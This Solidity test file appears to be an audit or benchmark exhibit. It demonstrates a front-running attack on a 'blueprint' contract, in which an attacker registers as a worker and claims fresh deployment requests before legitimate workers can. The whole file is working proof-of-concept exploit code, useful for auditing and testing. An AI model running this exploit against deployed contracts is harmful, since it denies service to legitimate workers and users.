// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);

    function _createReq(bytes32 pid) internal returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _attacker(ATTACKER);
        _victim(USER);
        _protocol(address(blueprint));

        // Attacker registers as a worker node
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Before attack: legitimate worker claims a fresh request
        bytes32 pid1 = keccak256("pid1");
        bytes32 req1 = _createReq(pid1);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legit claim before should succeed");

        // Attack: malicious worker claims a fresh request first
        bytes32 pid2 = keccak256("pid2");
        bytes32 req2 = _createReq(pid2);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: legitimate worker cannot claim the same fresh request
        vm.prank(WORKER);
        bool okAfter = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
